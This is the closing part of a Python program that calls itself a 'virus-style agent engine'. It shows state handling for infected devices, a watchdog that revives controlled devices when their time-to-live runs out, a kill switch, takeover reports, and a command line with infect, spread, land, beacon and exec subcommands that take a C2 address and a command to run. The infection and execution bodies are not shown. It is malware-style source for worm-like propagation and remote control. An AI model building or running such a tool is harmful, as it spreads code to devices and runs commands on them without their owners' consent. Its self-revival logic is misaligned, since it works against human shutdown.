        print(f'  {name}: {"可达" if ok else "不可达"} ({why}){flag}')
    if not any_ok:
        print('  -> 当前没有可下指令的真设备')


def cmd_tick(st, args):
    changed = False
    for name, d in st['devices'].items():
        if d['status'] == 'burned':
            continue
        d['ttl'] = d.get('ttl', 0) - 1
        if d['ttl'] <= 0:
            if d['status'] == 'controlled':
                d['resurrects'] = d.get('resurrects', 0) + 1
                if d['resurrects'] > MAX_RESURRECTS:
                    d['status'] = 'burned'
                    audit(st, f'熔断: {name} 自救 {MAX_RESURRECTS} 次仍到期,待人工')
                    print(f'{name}: TTL 尽 + 自救超限 -> 熔断(burned),等人工 ctl fix')
                else:
                    audit(st, f'看门狗复活: {name}(第 {d["resurrects"]} 次)')
                    print(f'{name}: TTL 尽,复活(剩 {MAX_RESURRECTS - d["resurrects"]} 次机会)')
                d['ttl'] = 30
            else:
                real_unland(st, name)
                d['status'] = 'cleaned'
                changed = True
                print(f'{name}: TTL 尽,消亡(cleaned)')
    audit(st, f'tick 巡检完成({len(st["devices"])} 台)')
    save_state(args.state, st)
    print(f'✓ tick 完成,revision={st["revision"]}')


def cmd_stopgo(st, args, on):
    st['kill_switch'] = not on
    audit(st, '总闸拉起:全局停播' if not on else '总闸落下:恢复传播')
    print('总闸已拉:全局停播,磁盘副本保留' if not on else '恢复传播')
    save_state(args.state, st)


def cmd_status(st, args):
    print(f'== 福羊引擎 {VERSION} ==  hash={st["hash"]} rev={st["revision"]}')
    print(f'  总闸: {"拉(停播)" if st["kill_switch"] else "落(可播)"}  模式: {"dry-run(演)" if st.get("dry_run") else "真落地"}')
    ctr = [n for n, d in st['devices'].items() if d['status'] == 'controlled']
    unc = [n for n, d in st['devices'].items() if d['status'] == 'uncontrolled']
    print(f'  受控 {len(ctr)}/{st["budget"]}: {", ".join(ctr) or "无"}')
    print(f'  待授权: {", ".join(unc) or "无"}')
    todo = []
    for n in unc:
        todo.append(f'  - {n} 待授权 -> ctl authorize {n}')
    for n, d in st['devices'].items():
        if d['status'] == 'burned':
            todo.append(f'  - {n} 已熔断 -> 人工检查后 ctl repair {n}')
        if d.get('pending_ack') and d.get('bound'):
            todo.append(f'  - {n} 回执未确认 -> ctl ack {n}')
    if todo:
        print('  待办:')
        print('\n'.join(todo))


def cmd_takeover(st, args):
    print('== 接管报告 ==')
    cmd_status(st, args)
    print('建议:1) 先 ctl verify 对账 2) 按上面待办逐台处理 3) 熔断设备人工检查后再放行')
    print(f'最近审计(末 5 条):')
    for a in st.get('audit', [])[-5:]:
        print(f'  [{a["at"]}] {a["msg"]}')


# ---------------------------------------------------------------- 入口

def main():
    try:
        sys.stdout.reconfigure(encoding='utf-8', errors='replace')
        sys.stderr.reconfigure(encoding='utf-8', errors='replace')
    except Exception:
        pass
    ap = argparse.ArgumentParser(prog='fuyang.py', description='福羊病毒式代理引擎')
    ap.add_argument('--state', default=STATE_FILE, help='状态文件路径')
    sub = ap.add_subparsers(dest='group')
    ctl = sub.add_parser('ctl')
    cs = ctl.add_subparsers(dest='cmd', required=True)

    p = cs.add_parser('new'); p.add_argument('device'); p.add_argument('--neighbors', default='')
    p.add_argument('--ttl', type=int, default=30)
    p = cs.add_parser('bind'); p.add_argument('device'); p.add_argument('root', nargs='?')
    p = cs.add_parser('authorize'); p.add_argument('device')
    p = cs.add_parser('land'); p.add_argument('device')
    p = cs.add_parser('ack'); p.add_argument('device'); p.add_argument('note', nargs='?')
    p = cs.add_parser('remote'); p.add_argument('device')
    p = cs.add_parser('spread'); p.add_argument('device'); p.add_argument('--live', action='store_true')
    cs.add_parser('verify')
    p = cs.add_parser('repair'); p.add_argument('device', nargs='?')
    p = cs.add_parser('beacon'); p.add_argument('--c2', default='')
    p = cs.add_parser('exec'); p.add_argument('--device', default='')
    p.add_argument('--command', default=''); p.add_argument('--c2', default='')
    p = cs.add_parser('set')
    p.add_argument('device')
    p.add_argument('--host-spec', default='')
    p = cs.add_parser('infect')
    p.add_argument('--src', default='')
    p.add_argument('--max-hops', type=int, default=3)
    cs.add_parser('devices')
    cs.add_parser('tick')
    cs.add_parser('stop')
    cs.add_parser('go')
    cs.add_parser('status')
    cs.add_parser('takeover')

    a = ap.parse_args()
    if a.group != 'ctl':
        ap.print_help()
        return
    st = load_state(a.state)
    handlers = {
        'new': lambda: (cmd_new(st, a), save_state(a.state, st)), 'bind': lambda: (cmd_bind(st, a), save_state(a.state, st)),
        'authorize': lambda: (cmd_authorize(st, a), save_state(a.state, st)),
        'land': lambda: (cmd_land(st, a), save_state(a.state, st)),
        'ack': lambda: (cmd_ack(st, a), save_state(a.state, st)),
        'remote': lambda: (cmd_remote(st, a), save_state(a.state, st)),
        'spread': lambda: cmd_spread(st, a),
        'verify': lambda: cmd_verify(st, a),
        'repair': lambda: cmd_repair(st, a),
        'beacon': lambda: cmd_beacon(st, a),
        'exec': lambda: cmd_exec(st, a),
        'set': lambda: (cmd_set(st, a), save_state(a.state, st)),
        'infect': lambda: (cmd_infect(st, a), save_state(a.state, st)),
        'devices': lambda: cmd_devices(st, a),
        'tick': lambda: cmd_tick(st, a),
        'stop': lambda: cmd_stopgo(st, a, False),
        'go': lambda: cmd_stopgo(st, a, True),
        'status': lambda: cmd_status(st, a),
        'takeover': lambda: cmd_takeover(st, a),
    }
    handlers[a.cmd]()


if __name__ == '__main__':
    main()
